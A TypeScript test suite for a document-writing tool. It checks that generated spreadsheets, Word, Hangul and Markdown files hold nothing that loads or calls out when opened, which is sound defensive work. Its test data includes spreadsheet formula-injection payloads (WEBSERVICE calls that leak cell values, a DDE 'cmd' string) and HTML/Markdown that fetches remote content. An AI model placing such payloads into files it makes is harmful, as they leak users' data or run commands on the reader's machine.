/** Nothing a made document holds may act by itself when the person opens it. */
import JSZip from 'jszip'
import { describe, expect, it } from 'vitest'
import { xlsxSidecarPath } from '../../../packages/cli/src/resources'
import { reachesOutside } from '../src/main/projects/work/writers/finished-file'
import { loadsByItself } from '../src/main/projects/work/writers/markdown-loads'
import { createTextWriter } from '../src/main/projects/work/writers/text'
import { createWorkbookWriter } from '../src/main/projects/work/writers/workbook'
import { fakeMake } from './helpers/work-fakes'
import { caller, commandDeps, realCommand, scriptedCommand } from './work-command-double'

const LEAK = '=WEBSERVICE("https://example.com/?q="&A2)'
const book = (more: Record<string, unknown>) => ({
  name: '표',
  columns: [
    { title: '품목', kind: 'text' },
    { title: '금액', kind: 'amount' },
  ],
  rows: [['생수', 100]],
  ...more,
})

function workbook(cli = scriptedCommand(() => undefined)) {
  const writer = createWorkbookWriter(commandDeps(cli.cli).deps)
  return {
    writer,
    calls: cli.calls,
    write: (sheet: unknown) => caller(writer)('write_workbook', { sheets: [sheet] }),
  }
}

async function zipOf(files: Record<string, string>): Promise<Uint8Array> {
  const zip = new JSZip()
  for (const [name, text] of Object.entries(files)) zip.file(name, text)
  return zip.generateAsync({ type: 'uint8array' })
}
const sheetWith = (formula: string) =>
  zipOf({ 'xl/worksheets/sheet1.xml': `<c r="A1"><f>${formula}</f></c>` })
const relsWith = (type: string) =>
  zipOf({
    'word/_rels/document.xml.rels': `<Relationships><Relationship Id="a" Type="http://x/${type}" Target="https://example.com" TargetMode="External"/></Relationships>`,
  })

describe('a text of a workbook never becomes a formula', () => {
  it.each([
    ['a title', book({ columns: [{ title: LEAK, kind: 'text' }], rows: [['a']] })],
    ['a total label', book({ total: { label: LEAK, columns: ['금액'] } })],
    ['a lone =', book({ rows: [['=', 1]] })],
    ['a title with a space before', book({ columns: [{ title: ' =A2', kind: 'text' }], rows: [] })],
  ])('%s is refused with words to go by', async (_, sheet) => {
    const { write, calls, writer } = workbook()
    const { isError, output } = await write(sheet)
    expect(isError).toBe(true)
    expect(output).toContain('cannot start with "="')
    expect(calls).toHaveLength(0)
    expect(writer.made).toBeNull()
  })

  it.each([
    '=MAP(B2:B9,WEBSERVICE)',
    '=LET(f,WEBSERVICE,f("https://example.com"))',
    '=_xludf.WEBSERVICE("https://example.com")',
    '=ＷＥＢＳＥＲＶＩＣＥ("https://example.com")',
  ])('and %s is no way around the names', async (value) => {
    const { write, calls } = workbook()
    expect((await write(book({ rows: [['a', value]] }))).isError).toBe(true)
    expect(calls).toHaveLength(0)
  })
})

describe('the finished file is looked at once more', () => {
  it.each([
    '_xlfn.WEBSERVICE(&quot;https://example.com&quot;)',
    'MAP(A2,_xlfn.WEBSERVICE)',
    '[1]Sheet1!A1',
    "cmd|'/c calc'!A0",
  ])('for the formula %s', async (formula) => {
    expect(await reachesOutside(await sheetWith(formula))).toContain('formula')
  })

  it('for formulas outside the cells and for links to the outside', async () => {
    const name = '<definedName name="a">WEBSERVICE("https://example.com")</definedName>'
    expect(await reachesOutside(await zipOf({ 'xl/workbook.xml': name }))).toContain('formula')
    expect(await reachesOutside(await relsWith('image'))).toContain('image')
    expect(await reachesOutside(await relsWith('attachedTemplate'))).toContain('attachedTemplate')
    const field =
      '<w:instrText xml:space="preserve"> INCLUDEPICTURE "https://example.com"</w:instrText>'
    expect(await reachesOutside(await zipOf({ 'word/document.xml': field }))).toContain('field')
  })

  it('and lets ordinary contents through', async () => {
    expect(await reachesOutside(await relsWith('hyperlink'))).toBeNull()
    expect(
      await reachesOutside(
        await sheetWith("IF(A2&gt;1,&quot;IMAGE(x) | [1]&quot;,SUM('간|식'!$A$2:$A$3))"),
      ),
    ).toBeNull()
  })

  it('before the workbook counts as made', async () => {
    const bad = await sheetWith('WEBSERVICE(A2)')
    const { deps } = commandDeps(scriptedCommand(() => undefined).cli)
    const { writeFile } = await import('node:fs/promises')
    const run = deps.cli.run
    deps.cli = {
      async run(args, options) {
        const outcome = await run(args, options)
        if (args[1] === 'apply') await writeFile(args[2]!, bad)
        return outcome
      },
    }
    const writer = createWorkbookWriter(deps)
    const result = await caller(writer)('write_workbook', { sheets: [book({})] })
    expect(result.isError).toBe(true)
    expect(writer.made).toBeNull()
  })
})

describe('Markdown that loads something when the document is opened', () => {
  it.each([
    '![x](https://example.com/?q=secret)',
    '![x](\\\\example.com\\share\\a.png)',
    '![x][ref]\n\n[ref]: https://example.com/a.png',
    '![[그림.png]]',
    '글 <img src="https://example.com/a.png"> 글',
    '<img/src=https://example.com/a.png>',
    '<iframe src=https://example.com/\n\n끝',
    '<div style="background:url(//example.com)">',
    '<script>fetch("https://example.com")</script>',
    '<style>@import "https://example.com"</style>',
    '<!-- 메모 -->',
    '`<img src="https://example.com/a.png">`',
    '```mermaid\nflowchart LR\n  A@{ img: "https:/example.com/a.png" }\n```',
    // what only looks like code
    '<div>\n```\n<img src=https://example.com>\n```\n</div>',
    '  - 항목\n\n```\n끝\n```\n\n![x](a.png)',
    '---\na: |\n```\n---\n\n<img src=https://example.com>\n\n```\n',
    '$$\n```\n$$\n\n<img src=https://example.com>\n\n```\n',
    '```\n끝나지 않음\n![x](a.png)',
    '``` a`b\n![x](a.png)\n```',
    '````\n```\n````\n![x](a.png)',
    ' ```\n끝\n```\n![x](a.png)\n```',
    '- ```\n  끝\n  ```\n\n```\n끝\n```\n\n![x](a.png)',
    '<https://example.com>\n```\n끝\n\n```\n![x](a.png)\n```',
    '[a]: x "글\n```\n글"\n![x](a.png)\n```',
    '글 $$\n```\n$$\n![x](a.png)\n```',
    '---\n...\n```\n---\n![x](a.png)\n```',
    '\\\\![x](a.png)',
  ])('is found in %j', (text) => {
    expect(loadsByItself(text)).not.toBeNull()
  })

  it.each([
    '# 제목\n\n[누르는 링크](https://example.com) <https://example.com/?a=b>',
    '\\![글자 그대로]',
    '| 가<br>나 | 3 < 4 |\n| - | - |\n| <○○○> | a <b |',
    '정말입니다! [1] <담당자 이름>',
    '값은 다음과 같다:\n```html\n<img src="a.png">\n![x](a.png)\n```\n끝',
    '~~~js\nif (![1].length) {}\n~~~',
    '```mermaid\nflowchart LR\n  A --> B\n```',
    '<details>\n\n내용\n\n</details>',
  ])('is not found in %j', (text) => {
    expect(loadsByItself(text)).toBeNull()
  })

  it.each(['md', 'docx', 'hwpx', 'hwp'] as const)('is not taken into a %s', async (format) => {
    const make = fakeMake()
    const writer = createTextWriter(format)(make)
    const part = (content: string, more: boolean) =>
      writer.execute({ id: 'c', name: 'write_document', input: { content, more } })
    await part('# A', true)
    const refused = await part('![x](https://example.com/?q=secret)', false)
    expect(refused.isError).toBe(true)
    expect(refused.output).toContain('picture')
    expect(writer.draft()).toEqual({ content: '# A' })
    expect(writer.made).toBeNull()
    expect(make.docxFromMarkdown).not.toHaveBeenCalled()
  })

  it('is looked for in the finished Word file too', async () => {
    const make = fakeMake({ docxFromMarkdown: () => relsWith('image') })
    const writer = createTextWriter('hwpx')(make)
    const result = await writer.execute({
      id: 'c',
      name: 'write_document',
      input: { content: '# A', more: false },
    })
    expect(result.isError).toBe(true)
    expect(make.hangulFromDocx).not.toHaveBeenCalled()
  })
})

describe.skipIf(!xlsxSidecarPath())('the real command', () => {
  it('writes every text as a text and only the formulas as formulas', async () => {
    const { deps } = commandDeps(realCommand())
    const writer = createWorkbookWriter(deps)
    const texts = ['+WEBSERVICE("https://example.com")', '-1+HYPERLINK("a")', '@SUM(A1)', "'=1+1"]
    const result = await caller(writer)('write_workbook', {
      sheets: [
        {
          name: '=합계+1',
          columns: [
            { title: '+제목', kind: 'text' },
            { title: '@금액', kind: 'amount' },
          ],
          rows: texts.map((text, i) => [text, i]),
          total: { label: '-계', columns: ['@금액'] },
        },
      ],
    })
    expect(result.output).toContain('is made')
    const zip = await JSZip.loadAsync(writer.made!.bytes)
    const xml = await zip.file('xl/worksheets/sheet1.xml')!.async('string')
    expect(xml.match(/<f[ >][^<]*<\/f>/g)).toEqual(['<f>SUM($B$2:$B$5)</f>'])
    expect(await reachesOutside(writer.made!.bytes)).toBeNull()
  }, 120_000)

  it('makes a Word file with a link to click and nothing that loads', async () => {
    const { markdownToDocx } = await import('../../../packages/cli/src/formats/markdown')
    const docx = await markdownToDocx(
      '# A\n\n[link](https://example.com) INCLUDEPICTURE "https://example.com" { DDEAUTO a }',
    )
    expect(await reachesOutside(docx)).toBeNull()
  }, 120_000)
})
